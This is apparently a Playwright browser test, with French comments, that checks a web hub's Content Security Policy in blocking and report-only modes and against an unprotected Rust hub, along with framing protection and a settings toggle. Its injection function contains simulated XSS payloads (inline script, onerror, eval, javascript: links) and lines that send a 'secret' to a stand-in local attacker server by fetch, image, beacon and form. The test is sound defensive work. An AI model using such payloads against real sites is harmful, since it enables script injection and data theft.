// Politique de sécurité de contenu (CSP) du hub C, audit F-09, dans un vrai navigateur (Chromium).
// Lancé par c/rtkc-hub/tools/verif_csp.py (make -C c/rtkc-hub verif-csp), qui démarre sur
// 127.0.0.1 le hub Rust et deux hubs C (mode « rapport seulement » par défaut, mode bloquant) :
//   CSP_HUB_RUST, CSP_HUB_RAPPORT, CSP_HUB_BLOQUANT : adresses des trois hubs ;
//   CSP_ADMIN_PASSWORD : mot de passe du compte admin du banc (tiré au hasard, jamais affiché) ;
//   CSP_BASE : une base présente dans les trois hubs ; CSP_CAPTURES : dossier de captures (facultatif).
// Vérifie :
//   1. mode bloquant : chaque page (/, /manuel, /help, et /rover, /aide, /vie-privee éteintes par défaut) chargée, et le back-office
//      parcouru écran par écran et onglet par onglet, sans AUCUNE violation de la politique. Hub C :
//      « / » mène à l'interface Vigie (écart voulu du 17/12/2026 : l'ancien back-office index.html
//      n'est plus servi) ; c'est elle qui est parcourue, page par page (vigie/*.html) ;
//   2. mode bloquant : une injection (script en ligne, gestionnaire onerror, eval, script d'un autre
//      serveur, lien javascript:, style, police d'un autre serveur, envoi de données dehors, <base>)
//      est refusée ;
//   3. mode rapport : la même injection passe (rien n'est bloqué) mais elle est signalée ;
//   4. hub Rust : la même injection passe sans rien signaler (état décrit par F-09) ; CSP_HUB_RUST
//      vide (sortie du Rust, étape 4 : réponses du hub Rust figées) : ces contrôles, qui ne décrivent
//      que le hub Rust, ne sont pas rejoués ;
//   5. hub C, dans les deux modes : la page ne se laisse pas mettre en cadre par un autre site ;
//   6. les tuiles de la carte reçoivent l'origine du hub comme référent, rien de plus.
// Aucune requête ne sort de la machine : tout autre serveur que les hubs est simulé ou refusé.
const fs = require('fs'), path = require('path'), http = require('http'), assert = require('assert');
// Playwright complet, ou « playwright-core » seul avec le Chrome de la machine (CSP_CHROME : CI).
let chromium;
try { ({ chromium } = require('playwright')); } catch { ({ chromium } = require('playwright-core')); }

const HUBS = { rust: process.env.CSP_HUB_RUST, rapport: process.env.CSP_HUB_RAPPORT, bloquant: process.env.CSP_HUB_BLOQUANT };
const PASSWORD = process.env.CSP_ADMIN_PASSWORD || '', BASE = process.env.CSP_BASE || '';
const CAPTURES = process.env.CSP_CAPTURES || '';
// Sans hub Rust (CSP_HUB_RUST vide) : ses contrôles, propres au Rust, sont laissés.
const AVEC_RUST = !!HUBS.rust;
if (!AVEC_RUST) { delete HUBS.rust; console.log('hub Rust absent (CSP_HUB_RUST vide) : contrôles propres au Rust non rejoués'); }
for (const [k, v] of Object.entries(HUBS)) assert(/^http:\/\/127\.0\.0\.1:\d+$/.test(v || ''), `adresse du hub ${k} absente (lancer par verif_csp.py)`);
assert(PASSWORD, 'CSP_ADMIN_PASSWORD absent');
if (CAPTURES) fs.mkdirSync(CAPTURES, { recursive: true });

// /manuel : manuel des opérateurs du hub C (/aide du Rust, écart voulu déclaré au banc,
// banc/scenarios/aide.json). /rover, /aide, /vie-privee : pages publiques Vigie du hub C, éteintes par défaut.
const PAGES = ['/', '/rover', '/manuel', '/help', '/aide', '/vie-privee'];
const ETEINTES = ['/rover', '/aide', '/vie-privee'];
const CADREES = PAGES.concat(['/health']);
const CADRES = Object.values(HUBS).flatMap((h) => CADREES.map((p) => h + p));
// Une vraie police servie par « l'autre site » : sans la politique, elle se chargerait.
const POLICE = fs.readFileSync(path.join(__dirname, '..', 'crates', 'charte', 'polices', 'BricolageGrotesque-variable.ttf'));
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
let checks = 0;
const failures = [];
function check(ok, what, detail) {
  checks++;
  if (!ok) { failures.push(what); console.log(`  ÉCHEC ${what}${detail === undefined ? '' : ' — ' + String(typeof detail === 'string' ? detail : JSON.stringify(detail)).slice(0, 600)}`); }
  return !!ok;
}
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

/** Un « autre site » sur la machine : sert un script, reçoit ce qu'une injection tenterait d'envoyer,
 *  et une page qui met le hub en cadre. Garde la liste de ce qu'il a reçu. */
async function autreSite() {
  const recus = [];
  const srv = http.createServer((req, res) => {
    recus.push(`${req.method} ${req.url}`);
    const u = new URL(req.url, 'http://x');
    if (u.pathname === '/police.ttf') { res.writeHead(200, { 'content-type': 'font/ttf', 'access-control-allow-origin': '*' }); res.end(POLICE); return; }
    if (u.pathname === '/mal.js') { res.writeHead(200, { 'content-type': 'text/javascript', 'access-control-allow-origin': '*' }); res.end('window.__ext = 1;'); return; }
    // Seules les pages des hubs essayés sont mises en cadre : rien de la requête n'est recopié.
    const cible = CADRES.find((c) => c === u.searchParams.get('u'));
    if (u.pathname === '/cadre' && cible) { res.writeHead(200, { 'content-type': 'text/html; charset=utf-8' }); res.end(`<!doctype html><title>autre site</title><iframe id="f" src="${cible}" width="600" height="400"></iframe>`); return; }
    res.writeHead(200, { 'content-type': 'image/png', 'access-control-allow-origin': '*' }); res.end(PNG);
  });
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  return { origin: `http://127.0.0.1:${srv.address().port}`, recus, close: () => new Promise((r) => srv.close(r)) };
}

/** Page neuve sur un hub : violations relevées (événement securitypolicyviolation et console), toute
 *  requête hors des serveurs locaux simulée (tuiles) ou refusée. */
async function ouvrir(browser, hub, permis = []) {
  const ctx = await browser.newContext({ viewport: { width: 1280, height: 900 }, locale: 'fr-FR' });
  const page = await ctx.newPage();
  const st = { violations: [], console: [], erreurs: [], dehors: [], tuiles: [], ws: [] };
  await ctx.exposeBinding('__cspNote', (_src, v) => { st.violations.push(v); });
  await ctx.addInitScript(() => {
    document.addEventListener('securitypolicyviolation', (e) => {
      window.__cspNote({ directive: e.effectiveDirective, bloque: e.blockedURI, mode: e.disposition, page: location.pathname + location.hash, extrait: (e.sample || '').slice(0, 80) });
    });
  });
  page.on('console', (m) => { if (/Content Security Policy|Content-Security-Policy/i.test(m.text())) st.console.push(m.text().slice(0, 300)); });
  page.on('pageerror', (e) => st.erreurs.push(String(e).slice(0, 200)));
  page.on('websocket', (w) => st.ws.push(w.url().replace(/token=[^&]+/, 'token=<jeton>')));
  await ctx.route((u) => !u.href.startsWith(hub) && !permis.some((p) => u.href.startsWith(p)), async (route) => {
    const req = route.request(), u = new URL(req.url());
    if (u.protocol === 'data:' || u.protocol === 'blob:' || u.protocol === 'about:') return route.continue();
    if (u.hostname === 'tile.openstreetmap.org') {
      st.tuiles.push({ url: req.url(), referer: (await req.allHeaders()).referer || '' });
      return route.fulfill({ status: 200, contentType: 'image/png', body: PNG });
    }
    st.dehors.push(req.url());
    return route.abort();
  });
  return { ctx, page, st };
}

/** Connexion à l'interface Vigie du hub C : la page de connexion, puis la session ouverte par l'API
 *  (même témoin que le formulaire), puis l'accueil. */
async function connecterVigie(page, hub) {
  await page.goto(hub + '/vigie/connexion.html', { waitUntil: 'load' });
  const s = await page.evaluate(async (mdp) => (await fetch('/api/v1/auth/login', { method: 'POST', headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ username: 'admin', password: mdp }) })).status, PASSWORD);
  check(s === 200, 'interface Vigie : connexion de l\'administrateur', s);
  await page.goto(hub + '/vigie/accueil.html', { waitUntil: 'load' });
  // La coquille dessine la page (onglets du menu) : sans session, elle serait renvoyée à la connexion.
  await page.waitForSelector('.tabs a', { timeout: 20000 });
  await sleep(1500);
  check(new URL(page.url()).pathname === '/vigie/accueil.html', 'interface Vigie : accueil ouvert avec la session', page.url());
}

/** Interface Vigie du hub C parcourue page par page (vigie/*.html, sauf connexion et invitation). */
async function parcourirVigie(page, hub) {
  const dossier = path.join(__dirname, '..', 'c', 'rtkc-hub', 'vigie');
  const pages = fs.readdirSync(dossier).filter((n) => n.endsWith('.html') && !['connexion.html', 'invitation.html'].includes(n)).sort();
  let ecrans = 0;
  for (const n of pages) {
    await page.goto(hub + '/vigie/' + n + (n === 'base.html' && BASE ? '#' + BASE : ''), { waitUntil: 'load' });
    await sleep(900);
    ecrans++;
  }
  return ecrans;
}

async function connecter(page, hub) {
  await page.goto(hub + '/', { waitUntil: 'load' });
  await page.waitForSelector('form[data-form=login]', { timeout: 20000 });
  await page.fill('form[data-form=login] input[name=username]', 'admin');
  await page.fill('form[data-form=login] input[name=password]', PASSWORD);
  await page.click('form[data-form=login] button');
  await page.waitForSelector('#nav a', { timeout: 20000 });
}

/** Ce qu'un attaquant ferait s'il arrivait à écrire dans la page. Rend ce qui a réussi. */
async function injecter(page, autre) {
  return page.evaluate(async (ext) => {
    const r = {};
    const attendre = (ms) => new Promise((ok) => setTimeout(ok, ms));
    // 1. Bloc <script> écrit dans la page.
    const s = document.createElement('script'); s.textContent = 'window.__inl = 1;'; document.head.appendChild(s);
    // 2. Gestionnaire en ligne (image cassée avec onerror), par innerHTML comme une injection HTML.
    const d = document.createElement('div'); d.innerHTML = '<img src="/inexistant-' + Date.now() + '" onerror="window.__evt = 1">'; document.body.appendChild(d);
    // 4. Script d'un autre serveur.
    await new Promise((ok) => { const x = document.createElement('script'); x.src = ext + '/mal.js'; x.onload = x.onerror = ok; document.head.appendChild(x); });
    // 5. Lien javascript:.
    const a = document.createElement('a'); a.href = 'javascript:void(window.__js = 1)'; document.body.appendChild(a); a.click();
    // 6. Feuille de style écrite dans la page, et feuille d'un autre serveur.
    const st = document.createElement('style'); st.textContent = '#csp-temoin { color: rgb(1, 2, 3) !important }'; document.head.appendChild(st);
    const t = document.createElement('p'); t.id = 'csp-temoin'; document.body.appendChild(t);
    // 6 bis. Police d'un autre serveur (seule celle du hub, /polices/, est permise : font-src 'self').
    try { const fo = new FontFace('Csp Ext', `url(${ext}/police.ttf)`); await fo.load(); r.police = fo.status === 'loaded' ? 1 : 0; } catch { r.police = 0; }
    // 7. Données envoyées dehors : fetch, image, balise, formulaire.
    try { await fetch(ext + '/vol-fetch?d=secret', { mode: 'no-cors' }); r.fetch = 1; } catch { /* refusé */ }
    await new Promise((ok) => { const i = new Image(); i.onload = () => { r.img = 1; ok(); }; i.onerror = ok; i.src = ext + '/vol-image?d=secret'; });
    try { navigator.sendBeacon(ext + '/vol-beacon', 'secret'); } catch { /* refusé */ }
    const f = document.createElement('form'); f.method = 'post'; f.action = ext + '/vol-formulaire'; f.target = 'csp-cible';
    const fr = document.createElement('iframe'); fr.name = 'csp-cible'; fr.hidden = true; document.body.appendChild(fr); document.body.appendChild(f); f.submit();
    // 8. <base> qui détournerait les adresses relatives de la page.
    const b = document.createElement('base'); b.href = ext + '/'; document.head.appendChild(b);
    r.base = new URL('x', document.baseURI).origin === ext ? 1 : 0;
    b.remove();
    await attendre(700);
    // 3. eval et Function : essayés ici, après une attente, c'est-à-dire par le code de la page et non
    // par la commande de l'outil d'essai (que le navigateur dispense de cette règle).
    try { (0, eval)('window.__eval = 1'); } catch { /* refusé */ }
    try { new Function('window.__fn = 1')(); } catch { /* refusé */ }
    try { setTimeout('window.__st = 1', 0); } catch { /* refusé */ }
    await attendre(100);
    r.st = window.__st ? 1 : 0;
    r.inl = window.__inl ? 1 : 0; r.evt = window.__evt ? 1 : 0; r.eval = window.__eval ? 1 : 0; r.fn = window.__fn ? 1 : 0;
    r.ext = window.__ext ? 1 : 0; r.js = window.__js ? 1 : 0;
    r.style = getComputedStyle(t).color === 'rgb(1, 2, 3)' ? 1 : 0;
    r.fetch = r.fetch || 0; r.img = r.img || 0;
    return r;
  }, autre.origin);
}
const TENTATIVES = ['inl', 'evt', 'eval', 'fn', 'st', 'ext', 'js', 'style', 'police', 'fetch', 'img', 'base'];
const NOMS = { inl: 'bloc <script> écrit dans la page', evt: 'gestionnaire onerror', eval: 'eval', fn: 'new Function', ext: 'script d\'un autre serveur',
  js: 'lien javascript:', style: 'bloc <style> écrit dans la page', police: 'police d\'un autre serveur', fetch: 'envoi par fetch vers un autre serveur', img: 'envoi par une image vers un autre serveur',
  st: 'setTimeout avec du texte', base: 'balise <base> vers un autre serveur' };

(async () => {
  const browser = await chromium.launch({
    args: ['--no-sandbox'],
    ...(process.env.CSP_CHROME ? { executablePath: process.env.CSP_CHROME } : {}),
  });
  const autre = await autreSite();
  try {
    // ---- 1. mode bloquant : aucune violation, page par page
    console.log('-- mode bloquant : chaque page, sans violation');
    for (const p of PAGES) {
      const { ctx, page, st } = await ouvrir(browser, HUBS.bloquant);
      const r = await page.goto(HUBS.bloquant + p, { waitUntil: 'load' });
      await sleep(p === '/rover' ? 2500 : 800);
      const h = r.headers();
      check(!!h['content-security-policy'] && !h['content-security-policy-report-only'], `${p} : politique bloquante reçue par le navigateur`);
      if (p === '/manuel' || p === '/help') {
        // Le filtre du sommaire (seul gestionnaire en ligne du hub, permis par son empreinte) marche.
        const avant = await page.locator('nav a:visible').count();
        await page.fill('nav input[type=search]', 'zzzzzz-introuvable');
        const apres = await page.locator('nav a:visible').count();
        check(avant > 5 && apres === 0, `${p} : le filtre du sommaire fonctionne sous la politique bloquante`, { avant, apres });
        await page.fill('nav input[type=search]', '');
        // Le script de la page (sommaire qui suit la lecture) a tourné : IntersectionObserver marque un lien.
        // Un titre amené dans la bande que le script observe (entre 20 % et 30 % du haut de la fenêtre).
        await page.evaluate(() => { const l = [...document.querySelectorAll('nav a')][2], t = document.getElementById(l.getAttribute('href').slice(1)); window.scrollTo(0, t.getBoundingClientRect().top + window.scrollY - window.innerHeight * 0.25); });
        await sleep(500);
        check(await page.locator('nav a.on').count() >= 1, `${p} : le script de la page s'exécute (sommaire suivi)`);
      }
      if (p === '/rover') {
        // Hub C : /rover est la page publique Vigie de l'application des rovers, éteinte par défaut
        // (réglage pages_publiques.rover) : 404 et la page « fonction éteinte », sans script ni
        // manifeste. Allumée, son service worker et son manifeste sont essayés par
        // scripts/test-hub-vigie-publiques-rover.cjs (essai_vigie_ui.py).
      }
      if (ETEINTES.includes(p)) {
        // /aide et /vie-privee : pages publiques Vigie (réglages pages_publiques.aide, .vie_privee),
        // éteintes par défaut de même ; allumées, essayées par essai_vigie_ui.py.
        check(r.status() === 404 && (await page.content()).includes('/vigie/publiques.css'), `${p} (hub C) : éteinte par défaut, page Vigie « fonction éteinte » en 404`, r.status());
        check(await page.evaluate(() => document.querySelectorAll('link[rel=manifest], script').length === 0), `${p} éteinte : ni manifeste ni script`);
        check(await page.evaluate(() => getComputedStyle(document.body).fontFamily !== '' && document.styleSheets.length >= 1), `${p} éteinte : la feuille de style Vigie est appliquée`);
      }
      if (p === '/') {
        // Hub C : « / » mène à l'interface Vigie (302 vers /vigie/accueil.html, puis la page de
        // connexion sans session), jamais à l'ancien back-office.
        check(new URL(page.url()).pathname.startsWith('/vigie/'), '/ (hub C) : l\'interface Vigie, pas l\'ancien back-office', page.url());
        // Police des titres de la charte, servie par le hub C lui-même : chargée sans violation.
        // Deux déclarations identiques (charte.css et le bloc des jetons recopié dans la page) : même adresse.
        const polices = await page.evaluate(async () => (await document.fonts.load('600 19px "Bricolage Grotesque"')).map((f) => f.status));
        check(polices.length >= 1 && polices.every((x) => x === 'loaded'), '/ : police des titres chargée depuis le hub (font-src \'self\')', polices);
      }
      check(st.violations.length === 0 && st.console.length === 0, `${p} : aucune violation de la politique`, { violations: st.violations.slice(0, 5), console: st.console.slice(0, 3) });
      check(st.dehors.length === 0, `${p} : aucune requête vers un autre serveur`, st.dehors.slice(0, 5));
      if (CAPTURES) await page.screenshot({ path: path.join(CAPTURES, 'bloquant' + (p === '/' ? '-connexion' : p.replace(/\//g, '-')) + '.png') });
      await ctx.close();
    }

    // ---- 1 bis. mode bloquant : le back-office parcouru en entier
    // Hub C : l'interface Vigie (l'ancien back-office, ses cartes Leaflet et ECharts et ses tuiles ne
    // sont plus servis par le hub C ; ils restent ceux du hub Rust). Vigie n'appelle aucun serveur de tuiles.
    console.log('-- mode bloquant : interface Vigie parcourue (session de l\'administrateur)');
    {
      const { ctx, page, st } = await ouvrir(browser, HUBS.bloquant);
      await connecterVigie(page, HUBS.bloquant);
      await sleep(6000); // accueil : débits en direct par le WebSocket du hub (une mesure toutes les 5 s)
      const ecrans = await parcourirVigie(page, HUBS.bloquant);
      console.log(`   ${ecrans} pages Vigie ouvertes ; WebSocket : ${st.ws.length}`);
      check(ecrans >= 30, 'interface Vigie : pages parcourues', ecrans);
      check(st.ws.some((u) => u.startsWith(HUBS.bloquant.replace('http', 'ws') + '/api/v1/ws')), 'interface Vigie : WebSocket du hub ouverte (connect-src \'self\')', st.ws.slice(0, 3));
      const distinctes = [...new Set(st.violations.map((v) => `${v.directive} ${v.bloque} ${v.page} ${v.extrait}`))];
      check(st.violations.length === 0 && st.console.length === 0, 'interface Vigie parcourue : aucune violation de la politique', { distinctes: distinctes.slice(0, 12), console: st.console.slice(0, 3) });
      check(st.dehors.length === 0 && st.tuiles.length === 0, 'interface Vigie parcourue : aucune requête vers un autre serveur', { dehors: st.dehors.slice(0, 5), tuiles: st.tuiles.length });
      if (CAPTURES) await page.screenshot({ path: path.join(CAPTURES, 'bloquant-vigie.png') });
      await ctx.close();
    }

    // ---- 2, 3, 4. injection : refusée en mode bloquant ; signalée en mode rapport ; libre sur le hub Rust
    console.log('-- injection de script et envoi de données dehors');
    // Hub C en mode rapport : /manuel, page qui suit le mode (les pages Vigie sont toujours bloquantes,
    // csp.h) ; « / » y mène à Vigie.
    for (const [nom, pages] of [['bloquant', ['/', '/manuel', '/aide', '/rover', '/vie-privee']], ['rapport', ['/manuel']], ['rust', ['/']]].filter(([n]) => HUBS[n])) {
      for (const p of pages) {
        const { ctx, page, st } = await ouvrir(browser, HUBS[nom], [autre.origin]);
        const n0 = autre.recus.length;
        if (p === '/' && nom === 'rust') await connecter(page, HUBS[nom]);
        else if (p === '/') await connecterVigie(page, HUBS[nom]); // hub C : « / » mène à Vigie
        else { await page.goto(HUBS[nom] + p, { waitUntil: 'load' }); await sleep(500); }
        st.violations.length = 0;
        const r = await injecter(page, autre);
        await sleep(500);
        const reussies = TENTATIVES.filter((k) => r[k]), recus = autre.recus.slice(n0);
        if (nom === 'bloquant') {
          for (const k of TENTATIVES) check(!r[k], `hub C bloquant ${p} : ${NOMS[k]} refusé`, r);
          check(recus.length === 0, `hub C bloquant ${p} : l'autre serveur n'a rien reçu`, recus);
          const dirs = new Set(st.violations.map((v) => v.directive));
          for (const d of ['script-src-elem', 'script-src-attr', 'script-src', 'style-src-elem', 'font-src', 'connect-src', 'img-src', 'form-action', 'base-uri'])
            check(dirs.has(d), `hub C bloquant ${p} : violation de ${d} signalée au navigateur`, [...dirs]);
          check(st.violations.every((v) => v.mode === 'enforce'), `hub C bloquant ${p} : violations en mode bloquant`);
        } else if (nom === 'rapport') {
          check(reussies.length === TENTATIVES.length, 'hub C rapport : rien n\'est bloqué (toutes les tentatives passent)', r);
          for (const x of ['/mal.js', '/vol-fetch', '/vol-image', '/vol-beacon', '/vol-formulaire']) check(recus.some((y) => y.includes(x)), `hub C rapport : l'autre serveur a reçu ${x} (rien n'est bloqué)`, recus);
          const dirs = new Set(st.violations.map((v) => v.directive));
          for (const d of ['script-src-elem', 'script-src-attr', 'style-src-elem', 'font-src', 'connect-src', 'img-src', 'form-action', 'base-uri'])
            check(dirs.has(d), `hub C rapport : violation de ${d} signalée (sans blocage)`, [...dirs]);
          check(st.violations.length > 0 && st.violations.every((v) => v.mode === 'report'), 'hub C rapport : violations en mode rapport seulement');
        } else {
          check(reussies.length === TENTATIVES.length, 'hub Rust : toutes les tentatives passent (F-09 non corrigée dans le Rust)', r);
          for (const x of ['/mal.js', '/vol-fetch', '/vol-image', '/vol-beacon', '/vol-formulaire']) check(recus.some((y) => y.includes(x)), `hub Rust : l'autre serveur a reçu ${x}`, recus);
          check(st.violations.length === 0, 'hub Rust : rien n\'est signalé (aucune politique)', st.violations.slice(0, 3));
        }
        await ctx.close();
      }
    }

    // ---- 5. mise en cadre par un autre site
    console.log('-- mise en cadre par un autre site');
    for (const nom of ['bloquant', 'rapport', 'rust'].filter((n) => HUBS[n])) {
      for (const p of nom === 'rust' ? ['/'] : CADREES) {
        const { ctx, page } = await ouvrir(browser, HUBS[nom], [autre.origin]);
        await page.goto(`${autre.origin}/cadre?u=${encodeURIComponent(HUBS[nom] + p)}`, { waitUntil: 'load' });
        await sleep(600);
        const f = page.frames().find((x) => x !== page.mainFrame());
        const url = f ? f.url() : '';
        const charge = url.startsWith(HUBS[nom]) && (await f.evaluate(() => document.documentElement.outerHTML.length).catch(() => 0)) > 200;
        if (nom === 'rust') check(charge, 'hub Rust : la page se laisse mettre en cadre (F-09 non corrigée dans le Rust)', url);
        else check(!!f && !charge, `hub C ${nom} ${p} : mise en cadre par un autre site refusée`, url);
        await ctx.close();
      }
    }

    // ---- 6. réglage dans le back-office : Système › Serveur › Sécurité (propre au hub C)
    console.log('-- réglage dans le back-office (Système › Pages publiques › Avancé)');
    const onglet = async (page) => {
      await page.evaluate(() => { location.hash = '#/serveur/securite'; });
      await page.waitForSelector('#hs-security h2', { timeout: 20000 });
      // La page a fini de se dessiner (un second rendu remettrait le formulaire à zéro).
      await page.waitForLoadState('networkidle', { timeout: 15000 }).catch(() => {});
      await sleep(800);
    };
    if (AVEC_RUST) {
      // Hub Rust : même page, routes absentes ; l'onglet le dit sans erreur.
      const { ctx, page, st } = await ouvrir(browser, HUBS.rust);
      await connecter(page, HUBS.rust);
      await onglet(page);
      check(await page.locator('#csp-rust').count() === 1, 'hub Rust : l\'onglet Sécurité dit « Disponible avec le hub C »');
      check(await page.locator('form[data-form=csp-mode]').count() === 0, 'hub Rust : pas de réglage proposé');
      check(st.erreurs.length === 0, 'hub Rust : onglet Sécurité sans erreur de script', st.erreurs);
      await ctx.close();
    }
    {
      // Le réglage se trouve dans le pli Avancé des pages publiques.
      const hub = HUBS.rapport;
      const { ctx, page, st } = await ouvrir(browser, hub);
      await connecterVigie(page, hub);
      const panneau = () => page.locator('[data-lang]:not([hidden]) #pp-avance');
      const choix = () => panneau().getByRole('switch', { name: 'Bloquer le contenu imprévu', exact: true });
      const ouvrirPages = async () => {
        await page.goto(hub + '/vigie/pages-publiques.html', { waitUntil: 'load' });
        await panneau().locator('summary').click({ timeout: 20000 });
        await choix().waitFor({ timeout: 20000 });
      };
      const servi = async () => {
        const h = (await page.request.get(hub + '/manuel')).headers();
        return h['content-security-policy'] ? 'bloquant' : h['content-security-policy-report-only'] ? 'rapport' : 'aucun';
      };
      await ouvrirPages();
      const texte = async () => (await panneau().innerText()).replace(/\s+/g, ' ');
      check(/Mode Rapport seulement/i.test(await texte()), 'Vigie, Sécurité des pages : mode en vigueur « rapport seulement »', (await texte()).slice(0, 200));
      check(/réglage de démarrage/.test(await texte()), 'Vigie, Sécurité des pages : dit que le mode vient du démarrage tant que rien n\'est enregistré');
      const options = await panneau().locator('.modes-pages li').allInnerTexts();
      check(options.length === 2 && /^Bloquant/.test(options[1]) && await choix().getAttribute('aria-checked') === 'false',
        'Vigie, Sécurité des pages : les deux choix sont décrits, rapport seulement par défaut', options);
      check(options.filter((l) => /recommandé/.test(l)).length === 1 && /^Rapport seulement \(recommandé pour commencer : .{20,}/.test(options[0].trim()),
        'Vigie, Sécurité des pages : le choix recommandé est marqué, avec sa raison', options);
      // Le relevé montre ce que les tentatives d'injection de tout à l'heure (mode rapport) ont fait signaler, sans adresse.
      const lignes = await panneau().locator('tbody tr').allInnerTexts();
      check(lignes.length > 0, 'Vigie, Sécurité des pages : le relevé liste les violations signalées en mode rapport', lignes.slice(0, 4));
      check(!/127\.0\.0\.1|https?:|mal\.js|vol-/.test(lignes.join(' ')), 'Vigie, Sécurité des pages : aucune adresse dans le relevé', lignes.slice(0, 4));
      // Le manuel a bien la section visée.
      const aide = await (await page.request.get(hub + '/manuel')).text();
      check(/id="securite-des-pages"/.test(aide) && /Rapport seulement/.test(aide), 'manuel (/manuel) : section « Sécurité des pages » présente');
      const help = await (await page.request.get(hub + '/help')).text();
      check(/id="page-security"/.test(help), 'help : section « Page security » présente');

      // Passage en mode bloquant depuis la page, sans redémarrage.
      check(await servi() === 'rapport', 'avant le réglage : mode rapport seulement servi');
      const dialogue = page.getByRole('dialog', { name: /Bloquer le contenu imprévu/ });
      await choix().click();
      await dialogue.waitFor();
      check(await servi() === 'rapport', 'le mode reste inchangé pendant la confirmation');
      await page.keyboard.press('Escape');
      await dialogue.waitFor({ state: 'hidden' });
      check(await servi() === 'rapport' && await choix().getAttribute('aria-checked') === 'false', 'annulation sans changement');
      await choix().click();
      await dialogue.getByRole('button', { name: 'Bloquer', exact: true }).click();
      await panneau().getByText('Réglage enregistré.', { exact: true }).waitFor({ timeout: 15000 });
      await panneau().locator('[role=switch][aria-checked=true]').waitFor();
      check(await servi() === 'bloquant', 'après le réglage : mode bloquant servi tout de suite');
      await ouvrirPages();
      check(/Mode Bloquant/i.test(await texte()) && /réglé ici/.test(await texte()), 'Vigie, Sécurité des pages : mode « bloquant » enregistré et annoncé comme réglé ici', (await texte()).slice(0, 200));
      check(await choix().getAttribute('aria-checked') === 'true', 'après rechargement : « bloquant » choisi');
      // /manuel suit le mode réglé : un script injecté y est refusé, la page elle-même ne viole rien.
      {
        const o = await ouvrir(browser, hub);
        await o.page.goto(hub + '/manuel', { waitUntil: 'load' });
        await sleep(500);
        const tentative = await o.page.evaluate(async () => {
          await null;
          const sc = document.createElement('script'); sc.textContent = 'window.__injecte = 1'; document.body.appendChild(sc);
          return window.__injecte === 1;
        });
        await sleep(500);
        check(tentative === false, 'mode bloquant réglé dans Vigie : un script injecté dans /manuel est refusé');
        check(o.st.violations.length === 1 && o.st.violations[0].mode === 'enforce', 'mode bloquant réglé dans Vigie : seule la tentative est signalée, /manuel elle-même ne viole rien', o.st.violations.slice(0, 4));
        await o.ctx.close();
      }
      // Retour au mode recommandé.
      await choix().click();
      await panneau().getByText('Réglage enregistré.', { exact: true }).waitFor({ timeout: 15000 });
      await panneau().locator('[role=switch][aria-checked=false]').waitFor();
      check(await servi() === 'rapport', 'retour au mode rapport seulement, à chaud');
      check(st.erreurs.length === 0, 'Vigie, Sécurité des pages : aucune erreur de script', st.erreurs);
      check(st.violations.length === 0, 'Vigie, Sécurité des pages : aucune violation de la politique', st.violations.slice(0, 4));
      if (CAPTURES) await page.screenshot({ path: path.join(CAPTURES, 'serveur-securite.png'), fullPage: true });
      await ctx.close();
    }
  } finally {
    await autre.close();
    await browser.close();
  }
  if (failures.length) { console.log(`ÉCHEC : ${failures.length} vérification(s) sur ${checks}`); process.exit(1); }
  console.log(`PASS ${checks} vérifications dans le navigateur`);
})().catch((e) => { console.error('ERREUR', e); process.exit(2); });
